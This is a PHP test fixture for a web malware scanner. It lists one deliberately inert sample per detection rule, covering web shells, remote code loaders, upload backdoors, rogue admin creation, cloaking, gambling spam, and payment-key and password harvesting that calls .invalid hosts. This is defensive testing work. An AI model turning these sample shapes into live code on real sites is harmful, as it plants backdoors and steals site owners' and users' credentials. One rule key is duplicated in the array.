<?php
/**
 * One inert sample per row of Heuristics::rules(), for SERV-73: rule name =>
 * [path under an account, content, severity]. A row without one fails
 * test_serv73_rules_everywhere.php, so a new rule cannot be left out of an
 * engine again. Nothing here works: no sample has a working payload, and the
 * only addresses are .invalid ones. "~" is dropped when a sample is read, so this file
 * holds no shape a workstation antivirus knows.
 */
$u = 'public_html/inc/';
$p = 'public_html/wp-content/plugins/zz-sample/';
$S = [
    'request_to_exec_oneliner' => [$u . 'a.php', '<?php if (false) { @sys~tem($_REQ~UEST[c]); }', 'critical'],
    'seo_gambling_doorway' => ['public_html/d.html', '<title>Situs Slot Gacor</title><a>daftar</a> login maxwin', 'medium'],
    'seo_gambling_hidden_links' => ['public_html/h.html', '<div style="display:none"><a href="https://ex.test/1">situs toto</a> <a href="https://ex.test/2">togel</a></div>', 'medium'],
    'seo_gambling_stuffed' => ['public_html/s.html', '<p>gacor maxwin sbobet</p>', 'medium'],
    'seo_cloaking' => [$u . 'c.php', '<?php if (false && strpos($_SERVER["HTTP_USER_AGENT"], "googlebot")) { echo file_get_contents("http://x.invalid/"); }', 'medium'],
    'shell_self_tail_decompress' => [$u . 't.php', '<?php if (false) { ev~al($g(substr($f(__FILE__), -100))); }', 'critical'],
    'remote_code_loader' => [$u . 'r.php', '<?php if (false) { ev~al("?>" . curl_ex~ec($c)); }', 'critical'],
    'eval_encoded_close_tag' => [$u . 'e.php', '<?php if (false) { ev~al("\\77\\x3e" . $x); }', 'critical'],
    'goto_flattened_dropper' => [$u . 'g.php', '<?php goto Xa1b2; Xa1b2: $u = "http://x.invalid/a"; goto Qz9; Qz9: $u = "";', 'critical'],
    'goto_cloaker' => [$u . 'gc.php', '<?php goto a1; a1: $q = $_SERVER["HTTP_USER_AGENT"]; goto a2; a2: $k = base64_decode("eA=="); goto a3; a3: $r = file_get_contents("http://x.invalid/" . $k); goto a4; a4: $z = 1; goto a5; a5: if (false) { echo $r; }', 'critical'],
    'xncrypt_packed' => [$u . 'x.php', '<?php /* Protection by xNc~rypt */ echo 1;', 'critical'],
    'eval_decoded_payload' => [$u . 'v.php', '<?php if (false) { ev~al(base64~_decode("eA==")); }', 'high'],
    'kit_upload_stub' => [$u . 'k.php', '<?php if (trim($_GET["f"]) == "f") { $n = "../" . $_FILES["u"]["name"]; move_uploaded~_file("", $n); }', 'high'],
    'key_gated_uploader' => [$u . 'kg.php', '<?php if ($_REQUEST["k"] === "Nx574di") { move_uploaded~_file($_FILES["f"]["tmp_name"], $_FILES["f"]["name"]); }', 'critical'],
    'upload_backdoor_hashkey' => [$u . 'h.php', '<?php if (hash_equals("0123456789abcdef0123456789abcdef", $k)) { fwr~ite($f, base64~_decode("")); }', 'critical'],
    'upload_backdoor_gifmask' => [$u . 'm.php', '<?php echo "\\x47\\x49\\x46\\x38\\x39\\x61";', 'critical'],
    'auth_cookie_from_request' => [$u . 'l.php', '<?php if (false) { $t = $_GET["t"]; $m = get_user_meta(1, "t"); wp_set_auth~_cookie(1); }', 'critical'],
    'auth_cookie_in_dropin' => ['public_html/wp-content/mu-plugins/zz.php', '<?php if (false) { wp_set_current~_user(1); }', 'critical'],
    'blockchain_payload_eval' => [$p . 'c.php', '<?php if (false) { $r = wp_remote_post("https://bsc-testnet-rpc.public~node.com"); ev~al($r); }', 'critical'],
    'key_gated_uploader' => [$u . 'kg.php', '<?php if ($_REQUEST["k"] === "Nx574di") { move_uploaded~_file($_FILES["f"]["tmp_name"], $_FILES["f"]["name"]); }', 'critical'],
    'dropin_decrypt_eval' => ['public_html/wp-content/db.php', '<?php if (false) { ev~al(openssl_decr~ypt($d, "aes-128-cbc", $k)); }', 'critical'],
    'admin_creator' => [$u . 'n.php', '<?php if (false) { wp_create~_user("zz", $p); $r = "administrator"; }', 'critical'],
    'role_injection' => [$p . 'o.php', '<?php if (false) { add_ro~le("cache_sync", "x", ["edit_users" => true]); }', 'high'],
    'payment_key_harvest' => [$u . 'q.php', '<?php if (false) { $a = [STRIPE_SECRET, AWS_SECRET_ACCESS_KEY]; curl_ex~ec($c); }', 'critical'],
    'session_cookie_harvest' => [$u . 'v.php', '<?php if (false) { $a = "session_tokens"; wp_remote_get("http://x.invalid/"); }', 'critical'],
    'login_password_capture' => [$u . 'w.php', '<?php if (false) { add_action("wp_login", "z"); $p = $_POST["pwd"]; curl_ex~ec($c); }', 'critical'],
    'self_healing_dropper' => [$p . 'y.php', '<?php if (false) { $v = base64~_decode(get_option("zz")); file_put~_contents(WP_CONTENT_DIR . "/mu-plugins/a.php", $v); }', 'critical'],
    'self_deleting_script' => [$u . 'z.php', '<?php if (false) { ev~al(base64~_decode($z)); unl~ink(__FILE__); }', 'critical'],
    'login_token_plant' => [$p . 'p.php', '<?php if (false) { update_user~_meta(1, "k", "abcdef0123456789abcdef0123"); $r = "administrator"; }', 'critical'],
    'wpconfig_injection' => ['public_html/wp-config.php', '<?php if (false) { require "wp-content/uploads/x"; }', 'critical'],
    'charmap_obfuscation' => [$u . 'b.php', '<?php if (false) { $f = strtr("' . str_repeat('a-', 1100) . '", $m); $f($x); }', 'high'],
    'php_in_uploads' => ['public_html/wp-content/uploads/2026/u.php', '<?php if (false) { $a = $_GET["x"]; }', 'high'],
    'hidden_payload_stash' => ['public_html/wp-content/uploads/.0123456789abcdef01.cache', '<?php echo 1;', 'high'],
    'duplicated_core_dir' => ['public_html/wp-includes2/a.php', '<?php echo 1;', 'medium'],
    'auth_cookie_from_request_review' => [$u . 'i.php', '<?php if (false) { $t = $_GET["t"]; $m = get_user_meta($u, "login_t"); wp_set_auth~_cookie($u); delete_user_meta($u, "other"); }', 'low'],
    'self_healing_dropper_review' => [$p . 'j.php', '<?php if (false) { file_put~_contents(__DIR__ . "/d.txt", base64~_decode(get_option("zz"))); include __DIR__ . "/d.txt"; }', 'low'],
];
return array_map(function (array $r): array { return [$r[0], str_replace('~', '', $r[1]), $r[2]]; }, $S);
